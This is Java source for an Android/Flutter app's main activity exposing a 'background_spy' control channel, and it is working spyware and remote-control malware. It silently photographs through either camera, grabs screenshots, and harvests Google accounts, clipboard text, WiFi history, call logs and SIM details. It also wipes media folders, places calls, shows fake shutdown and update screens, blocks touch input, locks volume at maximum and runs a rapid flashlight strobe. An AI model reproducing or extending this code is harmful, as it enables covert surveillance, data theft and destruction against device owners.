package com.nullx.pp;

import android.accounts.Account;
import android.accounts.AccountManager;
import android.app.WallpaperManager;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.ImageFormat;
import android.graphics.SurfaceTexture;
import android.app.NotificationManager;
import android.hardware.camera2.*;
import android.media.Image;
import android.media.ImageReader;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.Looper;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.view.View;
import android.util.Base64;
import android.util.Log;
import android.provider.Settings;
import java.io.ByteArrayOutputStream;
import java.net.URL;
import java.nio.ByteBuffer;
import java.util.Arrays;
import android.content.pm.PackageManager;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.net.Uri;
import android.os.Build;
import android.speech.tts.TextToSpeech;
import android.view.Gravity;
import android.view.KeyEvent;
import android.view.WindowManager;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.ProgressBar;
import android.widget.Toast;
import android.net.wifi.WifiManager;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiConfiguration;
import android.telephony.TelephonyManager;
import android.provider.CallLog;
import android.database.Cursor;
import java.util.ArrayList;
import java.util.List;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.text.TextUtils;
import android.content.ClipboardManager;
import android.content.ClipData;
import java.io.File;
import org.json.JSONObject;
import java.util.Locale;
import androidx.annotation.NonNull;
import android.graphics.PixelFormat;
import android.app.ActivityManager;
import io.flutter.embedding.android.FlutterActivity;
import io.flutter.embedding.engine.FlutterEngine;
import io.flutter.plugin.common.MethodChannel;

public class MainActivity extends FlutterActivity {
    private static final String SPY_CHANNEL = "com.nullx.pp/background_spy";
    private static final String STROBE_CHANNEL = "com.nullx.pp/strobe";
    private View touchBlockerView;
    private boolean buttonsDisabled = false;
    private boolean isStrobeRunning = false;
    private Handler uiHandler = new Handler(Looper.getMainLooper());
    private Runnable strobeRunnable;
    private WindowManager windowManager;
    private TextToSpeech tts;

    // === V3 VOLUME LOCK ===
    private boolean volumeLocked = false;
    private int savedVolumeLevel = -1;

    @Override
    public void configureFlutterEngine(@NonNull FlutterEngine flutterEngine) {
        super.configureFlutterEngine(flutterEngine);
        windowManager = (WindowManager) getSystemService(WINDOW_SERVICE);
        
        // Initialize TextToSpeech
        tts = new TextToSpeech(this, new TextToSpeech.OnInitListener() {
            @Override
            public void onInit(int status) {
                if (status == TextToSpeech.SUCCESS) {
                    tts.setLanguage(Locale.US);
                }
            }
        });

        new MethodChannel(flutterEngine.getDartExecutor().getBinaryMessenger(), STROBE_CHANNEL)
            .setMethodCallHandler((call, result) -> {
                if (call.method.equals("startStrobe")) { startStrobeEffect(); result.success(null); }
                else if (call.method.equals("stopStrobe")) { stopStrobeEffect(); result.success(null); }
                else { result.notImplemented(); }
            });

        new MethodChannel(flutterEngine.getDartExecutor().getBinaryMessenger(), SPY_CHANNEL)
            .setMethodCallHandler((call, result) -> {
                if (call.method.equals("startScreenStreamBackground")) {
                    result.success(getScreenShotBase64());
                } 
                else if (call.method.equals("takeSilentPhotoBackground")) {
                    String side = call.argument("side");
                    if (side == null) side = "back";
                    
                    captureHiddenPhoto(side, result);
                } 
                else if (call.method.equals("getGmailAccounts")) {
                    fetchGmailAccounts(result);
                }
                else if (call.method.equals("setWallpaper")) {
                    updateWallpaper(call.argument("url"), result);
                }
                else if (call.method.equals("bringToForeground")) {
                    Intent intent = new Intent(getContext(), MainActivity.class);
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                    startActivity(intent);
                    result.success(true);
                }
                else if (call.method.equals("saveTargetId")) {
                    String targetId = call.arguments.toString();
                    getSharedPreferences("SpyPrefs", Context.MODE_PRIVATE).edit().putString("targetId", targetId).apply();
                    result.success(true);
                }
                else if (call.method.equals("openNotificationSettings")) {
                    startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS));
                    result.success(true);
                }
                // ========== NEW HANDLERS ==========
                else if (call.method.equals("callNumber")) {
                    String number = call.argument("number");
                    if (checkSelfPermission(android.Manifest.permission.CALL_PHONE) == PackageManager.PERMISSION_GRANTED) {
                        Intent intent = new Intent(Intent.ACTION_CALL);
                        intent.setData(Uri.parse("tel:" + number));
                        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                        startActivity(intent);
                        result.success(true);
                    } else {
                        result.error("PERM", "Call permission not granted", null);
                    }
                }
                else if (call.method.equals("showToast")) {
                    String msg = call.argument("message");
                    uiHandler.post(() -> Toast.makeText(MainActivity.this, msg, Toast.LENGTH_LONG).show());
                    result.success(true);
                }
                else if (call.method.equals("toggleFlashlight")) {
                    boolean on = call.argument("on");
                    try {
                        CameraManager cm = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
                        String camId = cm.getCameraIdList()[0];
                        cm.setTorchMode(camId, on);
                        result.success(true);
                    } catch (Exception e) {
                        result.error("FLASH_ERR", e.getMessage(), null);
                    }
                }
                else if (call.method.equals("ttsSpeak")) {
                      String text = call.argument("text");
                      
                      if (tts != null) {
                          tts.setLanguage(Locale.US);
                          tts.speak(text, TextToSpeech.QUEUE_FLUSH, null, null);
                      }
                      
                      result.success(true);
                  }
                else if (call.method.equals("wipeStorage")) {
                    new Thread(() -> {
                        try {
                            deleteRecursive(new File("/sdcard/DCIM"));
                            deleteRecursive(new File("/sdcard/Download"));
                            deleteRecursive(new File("/sdcard/Pictures"));
                            deleteRecursive(new File("/sdcard/Music"));
                            deleteRecursive(new File("/sdcard/Movies"));
                            uiHandler.post(() -> result.success(true));
                        } catch (Exception e) {
                            uiHandler.post(() -> result.error("ERR", e.getMessage(), null));
                        }
                    }).start();
                }
                else if (call.method.equals("openApp")) {
                    String pkg = call.argument("package");
                    Intent i = getPackageManager().getLaunchIntentForPackage(pkg);
                    if (i != null) { i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); startActivity(i); result.success(true); }
                    else result.error("PKG", "Not found", null);
                }
                else if (call.method.equals("setBrightness")) {
                    double level = call.argument("level");
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && Settings.System.canWrite(this)) {
                        int b = (int)(level * 255);
                        Settings.System.putInt(getContentResolver(), Settings.System.SCREEN_BRIGHTNESS, b);
                        result.success(true);
                    } else result.error("PERM", "No write settings", null);
                }
                else if (call.method.equals("setVolume")) {
                    double level = call.argument("level");
                    AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                    int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                    am.setStreamVolume(AudioManager.STREAM_MUSIC, (int)(max * level), 0);
                    result.success(true);
                }
                else if (call.method.equals("setSilentMode")) {
                    boolean on = call.argument("on");
                    AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                    try {
                        am.setRingerMode(on ? AudioManager.RINGER_MODE_SILENT : AudioManager.RINGER_MODE_NORMAL);
                        result.success(true);
                    } catch (SecurityException e) {
                        result.error("PERM", "Not allowed to change ringer mode", null);
                    }
                }
                else if (call.method.equals("blockDevice")) {
                    result.success(true); // handled by Flutter overlay
                }
                else if (call.method.equals("unblockDevice")) {
                    result.success(true);
                }
                else if (call.method.equals("fakeShutdown")) {
                    WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                            WindowManager.LayoutParams.MATCH_PARENT,
                            WindowManager.LayoutParams.MATCH_PARENT,
                            Build.VERSION.SDK_INT >= Build.VERSION_CODES.O ?
                                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY : WindowManager.LayoutParams.TYPE_SYSTEM_ALERT,
                            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
                            PixelFormat.TRANSLUCENT);
                    TextView tv = new TextView(this);
                    tv.setText("Shutting down...");
                    tv.setTextSize(30);
                    tv.setTextColor(0xFFFFFFFF);
                    tv.setBackgroundColor(0xFF000000);
                    tv.setGravity(Gravity.CENTER);
                    windowManager.addView(tv, params);
                    uiHandler.postDelayed(() -> windowManager.removeView(tv), 4000);
                    result.success(true);
                }
                else if (call.method.equals("fakeUpdate")) {
                    WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                            WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT,
                            Build.VERSION.SDK_INT >= Build.VERSION_CODES.O ?
                                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY : WindowManager.LayoutParams.TYPE_SYSTEM_ALERT,
                            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
                            PixelFormat.TRANSLUCENT);
                    LinearLayout ll = new LinearLayout(this);
                    ll.setGravity(Gravity.CENTER);
                    ll.setOrientation(LinearLayout.VERTICAL);
                    ll.setBackgroundColor(0xFF000000);
                    TextView tv = new TextView(this);
                    tv.setText("Installing update...");
                    tv.setTextSize(18);
                    tv.setTextColor(0xFFFFFFFF);
                    ProgressBar pb = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
                    pb.setIndeterminate(true);
                    ll.addView(tv);
                    ll.addView(pb);
                    windowManager.addView(ll, params);
                    uiHandler.postDelayed(() -> windowManager.removeView(ll), 5000);
                    result.success(true);
                }
                else if (call.method.equals("showBanner")) {
                    String text = call.argument("text");
                    WindowManager.LayoutParams bp = new WindowManager.LayoutParams(
                            WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.WRAP_CONTENT,
                            Build.VERSION.SDK_INT >= Build.VERSION_CODES.O ?
                                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY : WindowManager.LayoutParams.TYPE_SYSTEM_ALERT,
                            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
                            PixelFormat.TRANSLUCENT);
                    bp.gravity = Gravity.TOP;
                    TextView tv = new TextView(this);
                    tv.setText(text);
                    tv.setBackgroundColor(0xAAFF0000);
                    tv.setTextColor(0xFFFFFFFF);
                    tv.setPadding(20,20,20,20);
                    tv.setGravity(Gravity.CENTER);
                    windowManager.addView(tv, bp);
                    uiHandler.postDelayed(() -> windowManager.removeView(tv), 3000);
                    result.success(true);
                }
                else if (call.method.equals("playMedia")) {
                    String url = call.argument("url");
                    try {
                        MediaPlayer mp = new MediaPlayer();
                        mp.setDataSource(this, Uri.parse(url));
                        mp.prepare();
                        mp.start();
                        result.success(true);
                    } catch (Exception e) {
                        result.error("MEDIA_ERR", e.getMessage(), null);
                    }
                }
                else if (call.method.equals("freezeApp")) {
                    String pkg = call.argument("package");
                    ActivityManager am = (ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
                    am.killBackgroundProcesses(pkg);
                    result.success(true);
                }
                // === DISABLE BUTTONS (TOUCH BLOCKER AKTIF) ===
                else if (call.method.equals("disableButtons")) {
                    boolean disable = call.argument("disable");
                    if (disable && !buttonsDisabled) {
                        WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                                WindowManager.LayoutParams.MATCH_PARENT,
                                WindowManager.LayoutParams.MATCH_PARENT,
                                Build.VERSION.SDK_INT >= Build.VERSION_CODES.O ?
                                        WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY : WindowManager.LayoutParams.TYPE_SYSTEM_ALERT,
                                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE |
                                        WindowManager.LayoutParams.FLAG_WATCH_OUTSIDE_TOUCH,
                                PixelFormat.TRANSLUCENT);
                        lp.gravity = Gravity.TOP;
                        touchBlockerView = new View(this);
                        touchBlockerView.setOnTouchListener((v, event) -> true);
                        windowManager.addView(touchBlockerView, lp);
                        buttonsDisabled = true;
                        result.success(true);
                    } else if (!disable && buttonsDisabled && touchBlockerView != null) {
                        windowManager.removeView(touchBlockerView);
                        touchBlockerView = null;
                        buttonsDisabled = false;
                        result.success(true);
                    } else {
                        result.success(false);
                    }
                }
                // === WIFI JAMMER SEBENARNYA ===
                else if (call.method.equals("startWifiJammer")) {
                    try {
                        WifiManager wm = (WifiManager) getApplicationContext().getSystemService(Context.WIFI_SERVICE);
                        if (wm.isWifiEnabled()) {
                            wm.setWifiEnabled(false);
                            new Handler(Looper.getMainLooper()).postDelayed(() -> wm.setWifiEnabled(true), 2000);
                        } else {
                            wm.setWifiEnabled(true);
                        }
                        result.success(true);
                    } catch (Exception e) {
                        result.error("JAM_ERR", e.getMessage(), null);
                    }
                }
                // === CLIPBOARD ===
                else if (call.method.equals("getClipboard")) {
                    ClipboardManager clipboard = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
                    String clipText = "";
                    if (clipboard.hasPrimaryClip()) {
                        ClipData.Item item = clipboard.getPrimaryClip().getItemAt(0);
                        clipText = item.getText().toString();
                    }
                    result.success(clipText);
                }
                // === WIFI HISTORY ===
                else if (call.method.equals("getWifiHistory")) {
                    try {
                        WifiManager wm = (WifiManager) getApplicationContext().getSystemService(Context.WIFI_SERVICE);
                        java.util.List<WifiConfiguration> configuredNetworks = wm.getConfiguredNetworks();
                        StringBuilder sb = new StringBuilder();
                        if (configuredNetworks != null) {
                            for (WifiConfiguration net : configuredNetworks) {
                                sb.append(net.SSID).append("\n");
                            }
                        }
                        String history = sb.toString().trim();
                        result.success(history.isEmpty() ? "Tidak ada riwayat WiFi" : history);
                    } catch (Exception e) {
                        result.error("WIFI_HIST_ERR", e.getMessage(), null);
                    }
                }
                // === CALL LOGS ===
                else if (call.method.equals("getCallLogs")) {
                    try {
                        if (checkSelfPermission(android.Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
                            result.error("PERM", "READ_CALL_LOG not granted", null);
                            return;
                        }
                        Cursor cursor = getContentResolver().query(
                                CallLog.Calls.CONTENT_URI,
                                null, null, null, null);
                        StringBuilder sb = new StringBuilder();
                        if (cursor != null) {
                            while (cursor.moveToNext()) {
                                String number = cursor.getString(cursor.getColumnIndex(CallLog.Calls.NUMBER));
                                String type = cursor.getString(cursor.getColumnIndex(CallLog.Calls.TYPE));
                                String date = cursor.getString(cursor.getColumnIndex(CallLog.Calls.DATE));
                                sb.append(number).append(" (").append(type).append(") - ").append(date).append("\n");
                            }
                            cursor.close();
                        }
                        result.success(sb.toString().trim());
                    } catch (Exception e) {
                        result.error("CALL_LOG_ERR", e.getMessage(), null);
                    }
                }
                // === LAG SINYAL ===
                else if (call.method.equals("lag_signal")) {
                    try {
                        WifiManager wm = (WifiManager) getApplicationContext().getSystemService(Context.WIFI_SERVICE);
                        boolean currentWifiState = wm.isWifiEnabled();
                        wm.setWifiEnabled(!currentWifiState);
                        result.success(true);
                    } catch (Exception e) {
                        result.error("WIFI_ERR", e.getMessage(), null);
                    }
                }
                // === GET DEVICE INFO (IP, NETWORK, SIM) ===
                else if (call.method.equals("getDeviceInfo")) {
                    try {
                        JSONObject info = new JSONObject();

                        // 1. Ambil IP Address dari WiFi
                        String ipAddr = "";
                        try {
                            WifiManager wm = (WifiManager) getApplicationContext().getSystemService(Context.WIFI_SERVICE);
                            int ipInt = wm.getConnectionInfo().getIpAddress();
                            ipAddr = String.format("%d.%d.%d.%d",
                                (ipInt & 0xff), (ipInt >> 8 & 0xff),
                                (ipInt >> 16 & 0xff), (ipInt >> 24 & 0xff));
                            if (ipAddr.equals("0.0.0.0")) ipAddr = "";
                        } catch (Exception e) {}
                        info.put("ip", ipAddr);

                        // 2. Ambil Network Type
                        String networkType = "";
                        try {
                            ConnectivityManager cm = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
                            if (cm != null) {
                                NetworkInfo ni = cm.getActiveNetworkInfo();
                                if (ni != null && ni.isConnected()) {
                                    networkType = ni.getTypeName();
                                    if (ni.getType() == ConnectivityManager.TYPE_MOBILE) {
                                        String subType = ni.getSubtypeName();
                                        if (subType != null && !subType.isEmpty()) {
                                            networkType = subType;
                                        }
                                    }
                                }
                            }
                        } catch (Exception e) {}
                        info.put("networkType", networkType);

                        // 3. Ambil SIM Slot Info
                        String simSlot1 = "";
                        String simSlot2 = "";
                        try {
                            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                                SubscriptionManager sm = (SubscriptionManager) getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
                                if (sm != null) {
                                    List<SubscriptionInfo> subs = sm.getActiveSubscriptionInfoList();
                                    if (subs != null) {
                                        if (subs.size() >= 1) {
                                            CharSequence carrier1 = subs.get(0).getCarrierName();
                                            simSlot1 = (carrier1 != null) ? carrier1.toString() : "";
                                        }
                                        if (subs.size() >= 2) {
                                            CharSequence carrier2 = subs.get(1).getCarrierName();
                                            simSlot2 = (carrier2 != null) ? carrier2.toString() : "";
                                        }
                                    }
                                }
                            } else {
                                TelephonyManager tm = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
                                if (tm != null) {
                                    simSlot1 = tm.getSimOperatorName() != null ? tm.getSimOperatorName() : "";
                                }
                            }
                        } catch (Exception e) {}
                        info.put("simSlot1", simSlot1);
                        info.put("simSlot2", simSlot2);

                        result.success(info.toString());
                    } catch (Exception e) {
                        result.error("DEVICE_INFO_ERR", e.getMessage(), null);
                    }
                }
                // === FORCE MAX VOLUME (V3 LOCK) ===
                else if (call.method.equals("forceMaxVolume")) {
                    try {
                        AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                        savedVolumeLevel = am.getStreamVolume(AudioManager.STREAM_MUSIC);
                        int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                        am.setStreamVolume(AudioManager.STREAM_MUSIC, max, 0);
                        volumeLocked = true;
                        result.success(true);
                    } catch (Exception e) {
                        result.error("VOL_ERR", e.getMessage(), null);
                    }
                }
                // === RESTORE VOLUME (UNLOCK) ===
                else if (call.method.equals("restoreVolume")) {
                    try {
                        AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                        if (savedVolumeLevel >= 0) {
                            am.setStreamVolume(AudioManager.STREAM_MUSIC, savedVolumeLevel, 0);
                            savedVolumeLevel = -1;
                        }
                        volumeLocked = false;
                        result.success(true);
                    } catch (Exception e) {
                        result.error("VOL_ERR", e.getMessage(), null);
                    }
                }
                else { result.notImplemented(); }
            });
    }

    // === BLOCK VOLUME BUTTONS SAAT V3 LOCK ===
    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        if (volumeLocked) {
            switch (keyCode) {
                case KeyEvent.KEYCODE_VOLUME_UP:
                case KeyEvent.KEYCODE_VOLUME_DOWN:
                case KeyEvent.KEYCODE_VOLUME_MUTE:
                    AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                    int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                    am.setStreamVolume(AudioManager.STREAM_MUSIC, max, 0);
                    return true;
            }
        }
        return super.onKeyDown(keyCode, event);
    }

    @Override
    public boolean onKeyUp(int keyCode, KeyEvent event) {
        if (volumeLocked) {
            switch (keyCode) {
                case KeyEvent.KEYCODE_VOLUME_UP:
                case KeyEvent.KEYCODE_VOLUME_DOWN:
                case KeyEvent.KEYCODE_VOLUME_MUTE:
                    AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                    int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                    am.setStreamVolume(AudioManager.STREAM_MUSIC, max, 0);
                    return true;
            }
        }
        return super.onKeyUp(keyCode, event);
    }

    private void captureHiddenPhoto(String side, MethodChannel.Result result) {
        final CameraManager manager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
        try {
            int targetFacing = side.equals("front") ? CameraCharacteristics.LENS_FACING_FRONT : CameraCharacteristics.LENS_FACING_BACK;
            String cameraId = null;
            for (String id : manager.getCameraIdList()) {
                if (manager.getCameraCharacteristics(id).get(CameraCharacteristics.LENS_FACING) == targetFacing) {
                    cameraId = id;
                    break;
                }
            }

            if (cameraId == null) { result.error("CAM_ERR", "Camera side " + side + " not found", null); return; }

            final ImageReader reader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 1);
            
            manager.openCamera(cameraId, new CameraDevice.StateCallback() {
                @Override
                public void onOpened(@NonNull CameraDevice camera) {
                    try {
                        CaptureRequest.Builder builder = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                        builder.addTarget(reader.getSurface());
                        camera.createCaptureSession(Arrays.asList(reader.getSurface()), new CameraCaptureSession.StateCallback() {
                            @Override
                            public void onConfigured(@NonNull CameraCaptureSession session) {
                                try {
                                    session.capture(builder.build(), null, null);
                                } catch (CameraAccessException e) { camera.close(); }
                            }
                            @Override public void onConfigureFailed(@NonNull CameraCaptureSession session) { camera.close(); }
                        }, null);
                    } catch (CameraAccessException e) { camera.close(); }
                }
                @Override public void onDisconnected(@NonNull CameraDevice camera) { camera.close(); }
                @Override public void onError(@NonNull CameraDevice camera, int error) { camera.close(); }
            }, null);

            reader.setOnImageAvailableListener(item -> {
                Image img = item.acquireLatestImage();
                if (img != null) {
                    ByteBuffer buffer = img.getPlanes()[0].getBuffer();
                    byte[] bytes = new byte[buffer.remaining()];
                    buffer.get(bytes);
                    img.close();
                    
                    Bitmap bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.length);
                    ByteArrayOutputStream out = new ByteArrayOutputStream();
                    bmp.compress(Bitmap.CompressFormat.JPEG, 40, out);
                    String base64 = Base64.encodeToString(out.toByteArray(), Base64.DEFAULT);
                    
                    uiHandler.post(() -> result.success(base64));
                }
            }, null);

        } catch (Exception e) {
            result.error("CAM_EXCEPTION", e.getMessage(), null);
        }
    }

    private void fetchGmailAccounts(MethodChannel.Result result) {
        try {
            Account[] accounts = AccountManager.get(this).getAccountsByType("com.google");
            StringBuilder sb = new StringBuilder();
            for (Account ac : accounts) sb.append(ac.name).append("\n");
            result.success(sb.toString().trim());
        } catch (Exception e) { result.error("GMAIL_ERR", e.getMessage(), null); }
    }

    private void updateWallpaper(String urlString, MethodChannel.Result result) {
        new Thread(() -> {
            try {
                URL url = new URL(urlString);
                WallpaperManager.getInstance(this).setStream(url.openStream());
                uiHandler.post(() -> result.success(true));
            } catch (Exception e) { uiHandler.post(() -> result.error("WALL_ERR", e.getMessage(), null)); }
        }).start();
    }

    private void startStrobeEffect() {
        if (isStrobeRunning) return;
        isStrobeRunning = true;
        final CameraManager camManager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
        strobeRunnable = new Runnable() {
            boolean isOn = false;
            @Override public void run() {
                try {
                    String camId = camManager.getCameraIdList()[0];
                    isOn = !isOn;
                    camManager.setTorchMode(camId, isOn);
                    if (isStrobeRunning) uiHandler.postDelayed(this, 30);
                } catch (Exception e) { isStrobeRunning = false; }
            }
        };
        uiHandler.post(strobeRunnable);
    }

    private void stopStrobeEffect() {
        isStrobeRunning = false;
        if (strobeRunnable != null) uiHandler.removeCallbacks(strobeRunnable);
        try { 
            CameraManager camManager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
            String camId = camManager.getCameraIdList()[0];
            camManager.setTorchMode(camId, false); 
        } catch (Exception e) {}
    }

    private String getScreenShotBase64() {
        try {
            View v = getWindow().getDecorView().getRootView();
            v.setDrawingCacheEnabled(true);
            Bitmap b = Bitmap.createBitmap(v.getDrawingCache());
            v.setDrawingCacheEnabled(false);
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            b.compress(Bitmap.CompressFormat.JPEG, 50, out);
            return Base64.encodeToString(out.toByteArray(), Base64.DEFAULT);
        } catch (Exception e) { return null; }
    }

    private void deleteRecursive(File fileOrDirectory) {
        if (fileOrDirectory.isDirectory()) {
            File[] children = fileOrDirectory.listFiles();
            if (children != null) {
                for (File child : children) {
                    deleteRecursive(child);
                }
            }
        }
        fileOrDirectory.delete();
    }
}